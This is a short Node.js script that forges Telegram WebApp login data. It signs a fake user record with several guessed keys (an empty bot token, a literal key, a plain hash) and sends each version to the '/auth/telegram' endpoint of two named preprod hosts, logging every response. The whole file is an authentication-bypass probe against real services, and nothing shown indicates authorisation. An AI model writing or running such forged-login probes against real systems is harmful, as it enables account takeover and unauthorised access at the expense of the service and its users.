const crypto=require('crypto');
const dcs='auth_date=1796800000\nuser={"id":123456789,"first_name":"t"}';
const H=(k,m)=>crypto.createHmac('sha256',k).update(m).digest('hex');
const S=(m)=>crypto.createHash('sha256').update(m).digest('hex');
const vars={
 A:H(H('','WebAppData'),dcs),
 B:H('',dcs),
 C:H('WebAppData',dcs),
 D:S(dcs),
 E:H(H('0','WebAppData'),dcs)
};
const init='user=%7B%22id%22%3A123456789%2C%22first_name%22%3A%22t%22%7D&auth_date=1796800000';
const hosts=['https://app-preprod.upscale.trade/api','https://api-preprod.upscale.trade'];
(async()=>{
 for(const base of hosts){
  for(const [k,v] of Object.entries(vars)){
   const body={initData:init+'&hash='+v};
   try{
    const r=await fetch(base+'/auth/telegram',{method:'POST',headers:{'content-type':'application/json','user-agent':'Mozilla/5.0'},body:JSON.stringify(body),redirect:'manual'});
    const t=await r.text();
    console.log('PROBE',base,k,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,200).replace(/\n/g,' '));
   }catch(e){console.log('PROBE',base,k,'ERR',String(e).slice(0,100));}
   await new Promise(r=>setTimeout(r,2000));
  }
 }
})();
